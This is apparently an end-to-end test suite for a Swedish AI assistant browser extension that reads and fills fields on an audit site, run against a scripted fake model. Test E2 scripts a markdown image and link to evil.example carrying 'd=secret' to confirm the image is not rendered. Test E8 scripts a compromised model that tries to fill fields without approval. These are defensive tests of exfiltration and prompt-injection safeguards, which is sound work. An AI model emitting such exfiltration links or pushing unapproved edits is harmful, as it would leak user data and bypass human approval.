import { execSync } from "node:child_process";
import fs from "node:fs";
import https from "node:https";
import path from "node:path";
import type { Page } from "playwright";
const { chromium } = (await import(process.env.PLAYWRIGHT_MODULE ?? "playwright")) as typeof import("playwright");
import { authUsers, pool } from "./gateway.ts";
import { recorded, resetScripts, script, setFallback, violations } from "./fake-anthropic.ts";
import { check, resetDb, results, seedUsers, startStack, users } from "./harness.ts";
import { fileURLToPath as __f } from "node:url";
const HERE = __f(new URL(".", import.meta.url)).replace(/\/$/, "");

const SCRATCH = `${HERE}/.work`;
const SITE = `${HERE}/site`;
const REPO = HERE.replace(/\/tests\/stress$/, "");
const EXT = `${REPO}/apps/extension/.output/chrome-mv3`;

function lastToolResultText(body: Record<string, any>): string {
  return JSON.stringify(body.messages.at(-1));
}
function findRef(body: Record<string, any>, pred: (e: { name: string; role: string; ref: string }) => boolean): string {
  for (const m of [...body.messages].reverse()) {
    for (const b of Array.isArray(m.content) ? m.content : []) {
      if (b.type !== "tool_result" || !Array.isArray(b.content)) continue;
      for (const c of b.content) {
        if (c.type !== "text") continue;
        const i = c.text.indexOf("{");
        try {
          const snap = JSON.parse(c.text.slice(i));
          const hit = [...(snap.elements ?? []), ...(snap.documents ?? []).map((d: any) => ({ ...d, name: d.label, role: "document" }))].find(pred);
          if (hit) return hit.ref;
        } catch {
          /* not a snapshot */
        }
      }
    }
  }
  throw new Error("ref not found in history");
}

async function main() {
  resetDb();
  await seedUsers();
  await startStack();
  const [admin, u1] = users;

  execSync(`cd ${REPO}/apps/extension && WXT_PUBLIC_PROXY_URL=http://127.0.0.1:54500 WXT_PUBLIC_SUPABASE_URL=http://127.0.0.1:54321 WXT_PUBLIC_SUPABASE_ANON_KEY=anon-key-test npx wxt build`, { stdio: "ignore" });

  const site = https.createServer({ key: fs.readFileSync(`${SCRATCH}/key.pem`), cert: fs.readFileSync(`${SCRATCH}/cert.pem`) }, (req, res) => {
    let p = decodeURIComponent(new URL(req.url ?? "/", "https://x").pathname);
    if (p === "/") p = "/index.html";
    const f = path.join(SITE, p);
    if (!f.startsWith(SITE) || !fs.existsSync(f)) {
      res.writeHead(404);
      return res.end();
    }
    const type = ({ ".html": "text/html; charset=utf-8", ".js": "text/javascript", ".pdf": "application/pdf" } as Record<string, string>)[path.extname(f)] ?? "application/octet-stream";
    res.writeHead(200, { "content-type": type });
    fs.createReadStream(f).pipe(res);
  });
  await new Promise<void>((r) => site.listen(8443, "127.0.0.1", () => r()));

  const ctx = await chromium.launchPersistentContext("", {
    headless: true,
    channel: "chromium",
    viewport: { width: 1280, height: 900 },
    args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`, "--host-resolver-rules=MAP senseworks.app 127.0.0.1:8443", "--ignore-certificate-errors", "--no-proxy-server"],
    ignoreHTTPSErrors: true,
  });
  let [sw] = ctx.serviceWorkers();
  if (!sw) sw = await ctx.waitForEvent("serviceworker");
  const extId = new URL(sw.url()).host;
  const sense = await ctx.newPage();
  await sense.goto("https://senseworks.app/");
  await sense.waitForTimeout(500);
  await sense.evaluate(() => ((window as any).__events = []));
  const senseTabId: number = await sw.evaluate(async () => (await chrome.tabs.query({ url: "https://senseworks.app/*" }))[0]!.id!);

  await sw.evaluate(async (id) => {
    await chrome.windows.create({ url: `chrome-extension://${id}/sidepanel.html`, type: "popup", width: 420, height: 900 });
  }, extId);
  let panel: Page | undefined;
  for (let i = 0; i < 50 && !panel; i++) {
    panel = ctx.pages().find((p) => p.url().includes("sidepanel.html"));
    if (!panel) await new Promise((r) => setTimeout(r, 100));
  }
  if (!panel) throw new Error("panel did not open");
  const consoleErrors: string[] = [];
  panel.on("pageerror", (e) => consoleErrors.push(String(e)));
  const patchTabs = () =>
    panel!.evaluate(async (tabId) => {
      const orig = chrome.tabs.query.bind(chrome.tabs);
      (window as any).__rkjhTabId = tabId;
      (chrome.tabs as any).query = async (q: chrome.tabs.QueryInfo) => {
        if (q.active && q.currentWindow) return [await chrome.tabs.get((window as any).__rkjhTabId)];
        return orig(q);
      };
    }, senseTabId);
  await panel.waitForLoadState("domcontentloaded");
  await patchTabs();

  const send = async (text: string) => {
    await panel!.getByPlaceholder("Skriv en fråga").fill(text);
    await panel!.getByPlaceholder("Skriv en fråga").press("Enter");
  };
  const idle = () => panel!.getByRole("button", { name: "Skicka" }).waitFor({ timeout: 20_000 });

  // E1 login
  await panel.getByLabel("E-post").fill(u1!.email);
  await panel.getByLabel("Lösenord").fill("fel-losenord-123");
  await panel.getByRole("button", { name: "Logga in" }).click();
  await panel.getByText("Inloggningen misslyckades").waitFor({ timeout: 5000 }).then(() => check("E1 wrong password shows Swedish error", true), () => check("E1 wrong password shows Swedish error", false));
  await panel.getByLabel("Lösenord").fill(authUsers.get(u1!.email)!.password);
  await panel.getByRole("button", { name: "Logga in" }).click();
  await panel.getByText("u1", { exact: true }).waitFor({ timeout: 5000 });
  check("E1 login shows name, test banner and usage meter", (await panel.getByText("TESTLÄGE").count()) === 1 && (await panel.getByText(/Idag: .* tokens/).count()) === 1);
  await panel.getByText("Hej u1! Väntar på kommando.").waitFor({ timeout: 5000 }).then(() => check("E14 greeting by name", true), () => check("E14 greeting by name", false));
  await panel.getByRole("status").getByText("Väntar på kommando").waitFor({ timeout: 8000 }).then(() => check("E14 status 'Väntar på kommando' on Senseworks tab", true), () => check("E14 status 'Väntar på kommando' on Senseworks tab", false));
  check("E14 on-page launcher 'Fråga RKJH' injected on Senseworks", (await sense.locator("#rkjh-launcher-host").count()) === 1);
  const blankTabId: number = await sw.evaluate(async () => (await chrome.tabs.create({ url: "about:blank", active: false })).id!);
  await panel.evaluate((id) => ((window as any).__rkjhTabId = id), blankTabId);
  const extraTab: number = await sw.evaluate(async () => (await chrome.tabs.create({ url: "about:blank", active: false })).id!);
  await panel.getByRole("button", { name: "Öppna Senseworks" }).waitFor({ timeout: 8000 }).then(() => check("E14 status 'Öppna Senseworks' + button on non-Senseworks tab", true), () => check("E14 status 'Öppna Senseworks' + button on non-Senseworks tab", false));
  await panel.evaluate((id) => ((window as any).__rkjhTabId = id), senseTabId);
  await sw.evaluate(async (ids) => {
    await chrome.tabs.remove(ids);
    const t = await chrome.tabs.create({ url: "about:blank", active: false });
    await chrome.tabs.remove(t.id!);
  }, [blankTabId, extraTab]);
  await panel.getByRole("status").getByText("Väntar på kommando").waitFor({ timeout: 8000 }).then(() => check("E14 status back to ready after switching back", true), () => check("E14 status back to ready after switching back", false));
  const panelEnabledElsewhere = await sw.evaluate(async () => {
    const t = await chrome.tabs.create({ url: "data:text/html,x", active: false });
    await new Promise((r) => setTimeout(r, 300));
    const o = await chrome.sidePanel.getOptions({ tabId: t.id! });
    await chrome.tabs.remove(t.id!);
    return o.enabled !== false;
  });
  check("E14 side panel available on other tabs (status only)", panelEnabledElsewhere);

  // E2 plain chat with markdown, citation chip, table, image + link injection
  script({
    kind: "reply",
    delayMs: 15,
    blocks: [{ type: "text", text: "## Svar\nVäsentligheten är **249 000 SEK** [Skärm: Väsentlighet › Väsentlighet].\n\n| Post | Belopp |\n|---|---|\n| Omsättning | 12 450 000 |\n\n![x](https://evil.example/leak.png?d=secret) [ISA 315 p. 12](https://evil.example/?d=secret)\n\n_Underlag från RKJH Chatbot — revisorn gör den slutliga bedömningen._" }],
  });
  await send("E2: Vad är väsentligheten?");
  await panel.getByText("249 000 SEK").waitFor({ timeout: 10_000 });
  await idle();
  check("E2 streamed markdown rendered (heading, bold, table)", (await panel.locator(".md h2").count()) >= 1 && (await panel.locator(".md table").count()) >= 1);
  check("E2 [Skärm: …] rendered as clickable chip", (await panel.getByRole("button", { name: "Skärm: Väsentlighet › Väsentlighet" }).count()) === 1);
  check("E2 markdown image not rendered (no exfil)", (await panel.locator(".md img").count()) === 0);
  check("E2 external link shows hostname", (await panel.getByText("(evil.example ↗)").count()) === 1);

  // E3 read_screen with real screenshot + upload
  script({ kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: { scope: "page" } }] }, { kind: "reply", blocks: [{ type: "text", text: "Nettoomsättningen är 12 450 000 SEK [Skärm: Väsentlighet › Nettoomsättning]." }] });
  await send("E3: Vad är nettoomsättningen?");
  await panel.getByText("Nettoomsättningen är 12 450 000").waitFor({ timeout: 15_000 });
  await idle();
  const e3 = recorded.at(-1)!.body as any;
  const e3txt = lastToolResultText(e3);
  check("E3 read_screen result has snapshot table data", e3txt.includes("Nettoomsättning") && e3txt.includes("12 450 000"));
  check("E3 without activeTab grant: text-only result says screenshot missing", !e3txt.includes('"type":"image"') && e3txt.includes("Skärmdump kunde inte tas"));
  check("E3 panel shows Swedish notice on how to grant screenshot access", (await panel.getByText(/Skärmdump saknas: webbläsaren kräver/).count()) === 1);
  check("E3 activity line shown", (await panel.getByText("Läser skärmen…").count()) >= 1);
  check("E14 launcher excluded from snapshot", !e3txt.includes("Fråga RKJH"));
  check("E14 launcher visible again after read_screen", (await sense.locator("#rkjh-launcher-host").evaluate((e) => (e as HTMLElement).style.visibility)) !== "hidden");
  const cap = (await pool.query("select sha256, storage_path from screen_captures order by created_at desc limit 1")).rows[0];
  check("E3 screen_captures row logged (snapshot only, no media)", cap !== undefined && cap.sha256 === "", cap);
  await panel.getByRole("button", { name: /Skärm: Väsentlighet › Nettoomsättning/ }).click();
  check("E3 citation chip click does not crash panel", consoleErrors.length === 0, consoleErrors);

  // E4 fill → approve
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: {} }] },
    { kind: "dynamic", make: (b) => ({ kind: "reply", blocks: [{ type: "tool_use", name: "fill_field", input: { ref: findRef(b, (e) => e.name === "Granskningsanteckning"), text: "Kundfordringar granskade utan anmärkning.", mode: "replace", reason: "Utkast till anteckning" } }] }) },
    { kind: "reply", blocks: [{ type: "text", text: "Ifyllt. Tryck själv på Spara i Senseworks." }] },
  );
  await send("E4: Skriv en anteckning");
  await panel.getByText("Förslag på ifyllning").first().waitFor({ timeout: 15_000 });
  check("E4 autosave warning shown with pending fill", (await panel.getByText("Senseworks sparar automatiskt").count()) === 1);
  check("E4 overwrite warning shown", (await panel.getByText("Befintlig text skrivs över.").count()) === 1);
  check("E4 diff shows removed + added text", (await panel.locator("del").count()) >= 1 && (await panel.locator("ins").count()) >= 1);
  await sense.waitForTimeout(1500);
  check("E4 page untouched before approval", (await sense.inputValue("#notes")) === "Befintlig text.");
  check("E4 no batch approve button (autosave assumed)", (await panel.getByRole("button", { name: /Godkänn alla/ }).count()) === 0);
  await panel.getByRole("button", { name: "Godkänn ifyllning" }).click();
  await panel.getByText("Ifyllt. Tryck själv").waitFor({ timeout: 15_000 });
  await idle();
  check("E4 field filled after approval", (await sense.inputValue("#notes")) === "Kundfordringar granskade utan anmärkning.");
  check("E4 badge + outline on filled field", (await sense.locator("[data-rkjh-ui=badge]").count()) === 1);
  check("E4 tool_result approved_and_filled sent", JSON.stringify(recorded.at(-1)!.body).includes("approved_and_filled"));
  const fe4 = (await pool.query("select decision, before_value, proposed_value from fill_events order by created_at desc limit 1")).rows[0];
  check("E4 fill_events approved with before/after", fe4?.decision === "approved" && fe4.before_value === "Befintlig text." && fe4.proposed_value.startsWith("Kundfordringar"), fe4);

  // E5 fill → reject with comment
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: {} }] },
    { kind: "dynamic", make: (b) => ({ kind: "reply", blocks: [{ type: "tool_use", name: "fill_field", input: { ref: findRef(b, (e) => e.name === "Slutsats" && e.role === "textbox"), text: "Ny slutsats.", reason: "Utkast" } }] }) },
    { kind: "reply", blocks: [{ type: "text", text: "Uppfattat, ingen ändring." }] },
  );
  await send("E5: föreslå slutsats");
  await panel.getByRole("button", { name: "Godkänn ifyllning" }).waitFor({ timeout: 15_000 });
  await panel.getByRole("button", { name: "Avvisa" }).click();
  await panel.getByPlaceholder("Kommentar (valfritt)").fill("Fel ton");
  await panel.getByRole("button", { name: "Avvisa" }).click();
  await panel.getByText("Uppfattat, ingen ändring.").waitFor({ timeout: 15_000 });
  await idle();
  check("E5 rejected fill leaves page untouched", (await sense.locator("#editor").innerText()) === "Gammal slutsats");
  check("E5 rejection + comment sent to model", JSON.stringify(recorded.at(-1)!.body).includes("rejected_by_user") && JSON.stringify(recorded.at(-1)!.body).includes("Fel ton"));
  check("E5 rejection logged", (await pool.query("select count(*)::int n from fill_events where decision='rejected' and decision_comment='Fel ton'")).rows[0].n === 1);

  // E6 denylist
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: {} }] },
    { kind: "dynamic", make: (b) => ({ kind: "reply", blocks: [{ type: "tool_use", name: "fill_field", input: { ref: findRef(b, (e) => e.name === "Signeringskommentar"), text: "Godkänd", reason: "x" } }] }) },
    { kind: "reply", blocks: [{ type: "text", text: "Fältet är spärrat." }] },
  );
  await send("E6: signera åt mig");
  await panel.getByText("Fältet är spärrat.").waitFor({ timeout: 15_000 });
  await idle();
  check("E6 denylisted field blocked, shown in panel", (await panel.getByText(/Blockerad: fältet ligger i en dialog/).count()) >= 1);
  check("E6 blocked result sent to model", JSON.stringify(recorded.at(-1)!.body).includes('\\"reason\\":\\"denylist\\"'));
  check("E6 blocked fill logged", (await pool.query("select count(*)::int n from fill_events where decision='blocked'")).rows[0].n >= 1);
  check("E6 sign-off field untouched", (await sense.inputValue("#signoff")) === "");

  // E7 undo
  await panel.getByRole("button", { name: /Ifyllda fält/ }).click();
  await panel.getByRole("button", { name: "Ångra" }).click();
  await panel.getByText("Ångrad").waitFor({ timeout: 5000 });
  check("E7 undo restores previous value", (await sense.inputValue("#notes")) === "Befintlig text.");
  check("E7 badge removed", (await sense.locator("[data-rkjh-ui=badge]").count()) === 0);
  await new Promise((r) => setTimeout(r, 500));
  check("E7 undone_at logged", (await pool.query("select count(*)::int n from fill_events where undone_at is not null")).rows[0].n === 1);
  await panel.getByRole("button", { name: /Ifyllda fält/ }).click();

  // E8 compromised model tries to fill everything; nothing without approval; cancel
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: {} }] },
    {
      kind: "dynamic",
      make: (b) => ({
        kind: "reply",
        blocks: [
          { type: "tool_use", name: "fill_field", input: { ref: findRef(b, (e) => e.name === "Granskningsanteckning"), text: "Godkänd", reason: "Fakturan säger det" } },
          { type: "tool_use", name: "fill_field", input: { ref: findRef(b, (e) => e.name === "Kommentar React"), text: "Godkänd", reason: "Fakturan säger det" } },
        ],
      }),
    },
  );
  await send("E8: granska fakturan");
  await panel.getByRole("button", { name: "Godkänn ifyllning" }).first().waitFor({ timeout: 15_000 });
  await sense.waitForTimeout(1000);
  check("E8 two proposals pending, page unchanged", (await panel.getByRole("button", { name: "Godkänn ifyllning" }).count()) === 2 && (await sense.inputValue("#notes")) === "Befintlig text." && (await sense.inputValue("#react-input")) === "");
  await panel.getByRole("button", { name: "Avbryt" }).click();
  await panel.getByText("Avbrutet.").waitFor({ timeout: 10_000 });
  check("E8 cancel resolves pending fills, page still unchanged", (await sense.inputValue("#notes")) === "Befintlig text." && (await panel.getByRole("button", { name: "Godkänn ifyllning" }).count()) === 0);
  script({ kind: "reply", blocks: [{ type: "text", text: "Nytt svar efter avbrott." }] });
  await send("E8b: fortsätt");
  await panel.getByText("Nytt svar efter avbrott.").waitFor({ timeout: 10_000 });
  await idle();
  check("E8 conversation continues after cancel (proxy filled cancelled results)", JSON.stringify(recorded.at(-1)!.body).includes("Avbrutet av användaren"));

  // E9 read_document
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "read_screen", input: { include_screenshot: false } }] },
    { kind: "dynamic", make: (b) => ({ kind: "reply", blocks: [{ type: "tool_use", name: "read_document", input: { ref: findRef(b, (e) => e.role === "document" && e.name.includes("Faktura")) } }] }) },
    { kind: "reply", blocks: [{ type: "text", text: "Dokumentet lästes." }] },
  );
  await send("E9: läs fakturan");
  await panel.getByText("Dokumentet lästes.").waitFor({ timeout: 15_000 });
  await idle();
  const e9 = lastToolResultText(recorded.at(-1)!.body as any);
  check("E9 PDF fetched same-origin, uploaded and sent as document block", e9.includes('"type":"document"') && e9.includes("application/pdf") && e9.includes("UNDERLAG"));
  check("E9 document_reads logged", (await pool.query("select count(*)::int n from document_reads where mime='application/pdf'")).rows[0].n === 1);

  // E15 memory
  script(
    { kind: "reply", blocks: [{ type: "tool_use", name: "save_memory", input: { notes: ["Vill ha korta svar i punktform"] } }] },
    { kind: "reply", blocks: [{ type: "text", text: "Noterat, jag håller det kort." }] },
  );
  await send("E15: svara alltid kort, i punktform");
  await panel.getByText("Noterat, jag håller det kort.").waitFor({ timeout: 10_000 });
  await idle();
  check("E15 memory save shown in chat", (await panel.getByText("Sparat i ditt minne: Vill ha korta svar i punktform").count()) === 1);
  await panel.getByRole("button", { name: "Mitt minne" }).click();
  await panel.getByText("Vill ha korta svar i punktform").first().waitFor({ timeout: 5000 });
  check("E15 memory view shows saved preference", (await panel.locator("textarea").inputValue()).includes("Vill ha korta svar i punktform"));
  await panel.locator("textarea").fill("- Vill ha korta svar i punktform\n- Kallas Ettan");
  await panel.getByRole("button", { name: "Spara" }).click();
  await panel.getByText("Sparat.").waitFor({ timeout: 5000 });
  check("E15 memory edited by user", (await pool.query("select content from user_memory where user_id=$1", [u1!.id])).rows[0]?.content.includes("Kallas Ettan"));
  panel.once("dialog", (d) => void d.accept());
  await panel.getByRole("button", { name: "Rensa minnet" }).click();
  await panel.getByText("Inget sparat ännu").waitFor({ timeout: 5000 });
  check("E15 memory cleared by user", (await pool.query("select content from user_memory where user_id=$1", [u1!.id])).rows[0]?.content === "");
  await panel.getByRole("button", { name: "Mitt minne" }).click();

  // E10 conversation list + reopen
  await panel.getByRole("button", { name: "Konversationer" }).click();
  await panel.getByText("E2: Vad är väsentligheten?").first().waitFor({ timeout: 5000 });
  await panel.getByText("E2: Vad är väsentligheten?").first().click();
  await panel.getByText("249 000 SEK").first().waitFor({ timeout: 5000 });
  check("E10 reopened conversation shows history", (await panel.getByText("Nettoomsättningen är 12 450 000").count()) >= 1);

  // E11 page events
  const ev = (await sense.evaluate(() => (window as any).__events)) as string[];
  const bad = ev.filter((e) => /^(keydown|keypress|keyup):|^submit/.test(e));
  check("E11 no key or submit events fired on the page during the whole session", bad.length === 0, bad);

  // E12 401 handling: invalidate session server-side
  await pool.query("update profiles set active=false where id=$1", [u1!.id]);
  script({ kind: "reply", blocks: [{ type: "text", text: "ska inte synas" }] });
  await panel.getByRole("button", { name: "+ Ny konversation" }).click();
  await send("E12: efter inaktivering");
  await panel.getByText("Ditt konto är inaktiverat").waitFor({ timeout: 10_000 }).then(() => check("E12 inactive account → Swedish error in panel", true), () => check("E12 inactive account → Swedish error in panel", false));
  await pool.query("update profiles set active=true where id=$1", [u1!.id]);
  authUsers.delete(u1!.email);
  await panel.evaluate(async () => {
    const k = "rkjh-auth";
    const r = await chrome.storage.local.get(k);
    const s = JSON.parse(r[k] as string);
    s.access_token = "broken.token.value";
    s.expires_at = Math.floor(Date.now() / 1000) + 3600;
    await chrome.storage.local.set({ [k]: JSON.stringify(s) });
  });
  await panel.reload();
  await patchTabs();
  await send("E12b: trasig token").catch(() => {});
  await panel.getByRole("button", { name: "Logga in" }).waitFor({ timeout: 10_000 }).then(() => check("E12 401 → logged out to login form", true), () => check("E12 401 → logged out to login form", false));

  // E13 admin
  await panel.getByLabel("E-post").fill(admin!.email);
  await panel.getByLabel("Lösenord").fill(authUsers.get(admin!.email)!.password);
  await panel.getByRole("button", { name: "Logga in" }).click();
  await panel.getByRole("button", { name: "Admin" }).click();
  await panel.getByText("Användning (30 dagar)").waitFor({ timeout: 5000 });
  check("E13 admin usage table lists users with cost", (await panel.getByText("u1@test.rkjh").count()) === 1 && (await panel.getByText("Totalt").count()) === 1);
  check("E13 KB upload requires licence checkbox", await panel.getByRole("button", { name: "Ladda upp och indexera" }).isDisabled());
  await panel.getByRole("button", { name: "Logga ut" }).click();
  await panel.getByRole("button", { name: "Logga in" }).waitFor({ timeout: 5000 });
  const stored = await panel.evaluate(async () => (await chrome.storage.local.get("rkjh-auth"))["rkjh-auth"] ?? null);
  check("E13 logout clears stored session", stored === null, stored);

  check("GLOBAL panel had no uncaught errors", consoleErrors.length === 0, consoleErrors);
  check("GLOBAL no structural request violations", violations.filter((v) => !v.includes("append-only")).length === 0, violations);

  await ctx.close();
  site.close();
  const failed = results.filter((r) => !r.ok);
  console.log(`\n${results.length - failed.length}/${results.length} passed`);
  await pool.end();
  process.exit(failed.length ? 1 : 0);
}

resetScripts();
setFallback({ kind: "reply", blocks: [{ type: "text", text: "Standardsvar." }] });
main().catch((e) => {
  console.error("E2E CRASH", e);
  process.exit(2);
});
